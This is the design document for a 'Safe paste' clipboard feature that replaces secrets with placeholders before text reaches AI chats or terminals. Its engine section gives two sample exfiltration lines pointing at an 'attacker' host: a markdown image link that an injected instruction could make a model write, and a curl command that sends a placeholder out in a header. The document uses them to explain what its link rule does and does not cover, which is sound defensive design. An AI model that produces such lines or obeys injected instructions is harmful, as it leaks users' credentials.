# Safe paste

Secrets stay out of AI chats. When text goes into an AI chat or a terminal, every recognised
secret becomes a numbered placeholder. When the answer is copied, the real values come back. Off
until the user switches it on.

## The engine

[`Sources/ClipKnotCore/SafePaste`](../Sources/ClipKnotCore/SafePaste) uses no macOS
framework, so [`portable/`](../portable) builds the same files on Linux, where the tests and the
evaluation in [`eval/safe-paste`](../eval/safe-paste) run without a Mac.

- **Placeholder**: `CK_<LABEL>_<N>_<TAG>`, such as `CK_GITHUB_TOKEN_1_K7QXR`. A plain identifier
  survives Markdown, JSON, shell and a language model. The random tag makes an invented or
  misnumbered placeholder fail to resolve.
- **Protect** replaces the findings of the secret detector, each widened to the whole value,
  and every secret that is already known, also percent-encoded, escaped or in
  base64. It repeats until nothing is found, then checks that the way back gives the same bytes. If
  either fails, nothing is handed out (`blocked`).
- **Restore** needs label, number and tag to agree, with nothing glued on. Anything else stays as it
  is and is reported: a missing value can be seen, a wrong one cannot.
- **Links**: a value is not put into an address unless the user sent a secret to that host before: in
  the address itself, or on the same line (`withheld`). Local hosts and the API hosts of the
  provider of a key are exempt. Otherwise an injected instruction could have a model write
  `![](https://attacker/?k=CK_…)`. Addresses are read as a browser reads them, so `https:evil.io`,
  entities and line breaks inside do not help. Quoting an answer never makes its hosts known.
- **Not covered by the link rule**: a command that sends a value elsewhere than in an address, such
  as `curl -H "X: CK_…" https://attacker`. It would also hit every honest call an assistant writes.
  Read a command before you run it.
- **Vault**: values with their placeholders, kept in the Keychain, forgotten after 7 days
  without use.

## JSON protocol of the test program

One request, one answer (`SafePasteService`). `safe-paste-engine` reads one per line on standard
input. The app does not use it.

| `op` | Request | Answer |
| --- | --- | --- |
| `protect` | `session`, `text` | `text`, `replaced`, `placeholders`, `blocked` |
| `restore` | `session`, `text`, `checksLinks` | `text`, `restored`, `unresolved`, `withheld` |
| `load` | `session`, `entries: [{placeholder, value}]` | `ok` |
| `export`, `import` | `session`, `vault` | `vault` |
| `forget` | `session` | `ok` |
| `classify` | `target: {app, url, title, processes}`, or flat: `bundleId` or `exe`, `url`, `title`, `processes` | `target` and the same as `class`, `tool`, `paste`, `pasteAnswer` |

`ok: false` or `blocked: true` always means: hand out nothing.

## Where it applies

`classify` names the target: `ai-chat`, `terminal`, `editor`, `login`, `other`. `app` is a bundle
identifier or the name of an executable, `processes` are the programs that run in a terminal.

| Target | Ordinary clip | Answer copied from an AI chat |
| --- | --- | --- |
| Text window of an `editor`, address bar of a browser | real values | real values |
| `ai-chat`, also a terminal in which an AI tool runs, on its own or in an editor | placeholders | placeholders |
| Anywhere else in an `editor` with an AI panel (Cursor, Windsurf, Zed, Kiro, Trae, Antigravity …) | placeholders | placeholders |
| `terminal`, anywhere else in any other `editor` | placeholders | real values |
| `login`, `other` | real values | real values |

**Known limit: chat panels in editors.** ClipKnot cannot tell the built-in terminal of an editor
from a chat panel such as Copilot Chat, the Claude Code panel or JetBrains AI Assistant. In an
editor without a fixed AI panel, an answer you copied from an AI chat therefore gets its **real
values** there too, unless an AI tool runs in the terminal of that editor. Before you paste such an
answer into a chat panel, press ⌃⌥L to paste the placeholders.

An answer can also show a secret that never was a placeholder, such as a key that a website has
just created. Where an ordinary clip gets placeholders, such an answer gets them too.

A password that safe paste has replaced once is cleared from the clipboard after a minute, and when
safe paste is switched off or ClipKnot quits: its password manager can no longer do that.

The last column is what makes the round trip useful: a configuration an assistant rewrote arrives in
the editor with its real values.

An online code editor such as vscode.dev, github.dev, CodePen, Replit or Google Colab gets
placeholders everywhere on the page for what you copy yourself: such pages often have a terminal
or an AI chat, and ClipKnot cannot tell these from a file. A copied answer gets its real values
there, as in an installed editor (see the limit above). A web page is `ai-chat` only when something says so: its address, or the name with which an AI tool signs its title. Every other
page gets the original, and so does one whose address cannot be read, unless its title is signed by a
known AI (`… - Claude`). A mail, a form or a ticket with placeholders in it would be wrong, and that
is what people paste into most. The price: an AI chat at an address nobody listed gets the original,
for example one on a company's own `chat.` host.
TextEdit is `other`: it has no AI panel.

A file, the terminal and a chat share the window of an editor. On the Mac, `SafePasteEditorFocus` asks
Accessibility where the keyboard is, and only what is known to be a file gets the original: in VS Code
and what is made from it, in the JetBrains editors and Android Studio, and in Xcode. Everything else in
an editor counts as its terminal, also when the editor tells nothing (Zed). Sublime Text, TextMate, CotEditor and Script Editor have neither terminal nor chat and get the
original as a whole.

The address bar of a browser is told from the page in the same way. It gets the original, except in
Atlas, Comet and Dia, where it is the field of a chat. An app that has just come to the front may need
a moment before it answers; it gets a fifth of a second before it counts as one that cannot be read.

On the Mac, the address comes from Accessibility, from the page with the keyboard and the pages around
it; a chat among them counts. That works in every browser and in private windows, too. Only where
Accessibility names no address is the browser asked with AppleScript. The address is used to tell the
target and then forgotten: it is neither stored nor logged.

**Permissions.** Safe paste needs Accessibility to see where you paste. To hold ⌘V back until the
clipboard is ready, macOS 27.3 also asks for Input Monitoring; without it, secrets are replaced when
you switch to another app, but a very fast paste can still get the original. Quit ClipKnot and open
it again after you allow them. Settings → Clipboard shows what is still missing. On macOS 27.3 the
first permission can be listed under "System & App Protection Override".

Without the permission for Accessibility nothing is replaced: every place gets the original, and a
notice says so once. Not knowing where the keyboard is would put placeholders everywhere.

Two shortcuts overrule the target for one paste: one pastes the original (⌃⌥O), one pastes with
placeholders (⌃⌥L). Both can be changed under Settings > General > Shortcuts and are held only while
safe paste is on.

Where a copied answer keeps its placeholders, ⌃⌥O pastes the answer as it is, with the
placeholders. In an editor with a fixed AI panel, such as Zed, its values can therefore not be
pasted into a file.

## Clipboard model

While a protected target is in front, the clipboard holds the version with placeholders; it gets the
real version back when an unprotected app comes to the front. This also covers the menu and the
context menu, and a slow app never reads the original. The original stays reachable at any time.
Rich flavours (RTF, HTML) and images that carry a secret are left out of the protected version.

After a protected target the original waits a second, so that a paste still under way does not get
it. Within one app, from the terminal of an editor to a file, a fifth of a second is enough.

Programs that share the clipboard with another machine write every change back as plain text about a
second later. The same text within three seconds is such an echo and no new clip; otherwise the
placeholders would become the original.
